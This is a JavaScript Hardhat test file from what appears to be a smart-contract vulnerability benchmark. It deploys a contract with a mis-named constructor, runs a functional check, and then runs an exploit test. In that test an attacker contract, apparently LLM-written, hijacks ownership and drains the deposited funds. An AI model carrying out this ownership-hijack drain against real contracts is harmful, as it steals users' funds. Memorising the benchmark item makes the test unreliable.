const fs = require("fs");
const path = require("path");
const { expect } = require("chai");
const { ethers, network } = require("hardhat");

describe("incorrect_constructor_name2 access control", function () {
  const artifactPath = path.join(
    __dirname,
    "../../artifacts/contracts/dataset/access_control/incorrect_constructor_name2.sol/Missing.json"
  );

  async function deployVictim() {
    const json = JSON.parse(fs.readFileSync(artifactPath));
    const F = await ethers.getContractFactory(json.abi, json.bytecode);
    const victim = await F.deploy();
    await victim.waitForDeployment();
    return victim;
  }

  it("functional check", async function () {
    const [owner] = await ethers.getSigners();
    const victim = await deployVictim();
    const victimAddr = await victim.getAddress();

    // On the original contract, ownership is set via the mis-named "constructor".
    // On a correct fix (real constructor) ownership is already set at deploy,
    // and this method simply does not exist, so we skip it.
    if (typeof victim.missing === "function") {
      try {
        const initTx = await victim.missing();
        await initTx.wait();
      } catch (e) {}
    }

    // Honest user deposits funds via the payable fallback.
    const depositAmount = ethers.parseEther("1");
    const depTx = await owner.sendTransaction({ to: victimAddr, value: depositAmount });
    await depTx.wait();

    expect(await ethers.provider.getBalance(victimAddr)).to.equal(depositAmount);

    // Owner withdraws their own funds.
    const wTx = await victim.withdraw();
    await wTx.wait();

    expect(await ethers.provider.getBalance(victimAddr)).to.equal(0n);
  });

  it("exploit", async function () {
    const [deployer, user] = await ethers.getSigners();
    const victim = await deployVictim();
    const victimAddr = await victim.getAddress();

    // An innocent user funds the contract.
    const funded = ethers.parseEther("5");
    const fundTx = await user.sendTransaction({ to: victimAddr, value: funded });
    await fundTx.wait();
    expect(await ethers.provider.getBalance(victimAddr)).to.equal(funded);

    // Deploy attacker.
    const AttackF = await ethers.getContractFactory(
      "contracts/llm/incorrect_constructor_name2_attack.sol:Attacker"
    );
    const attacker = await AttackF.connect(deployer).deploy(victimAddr);
    await attacker.waitForDeployment();
    const attackerAddr = await attacker.getAddress();

    // Attacker hijacks ownership and drains the contract.
    const atkTx = await attacker.attack();
    await atkTx.wait();

    // Attack succeeded: the victim is drained and the attacker holds the loot.
    expect(await ethers.provider.getBalance(victimAddr)).to.equal(0n);
    expect(await ethers.provider.getBalance(attackerAddr)).to.equal(funded);
    expect(await attacker.balance()).to.equal(funded);
  });
});
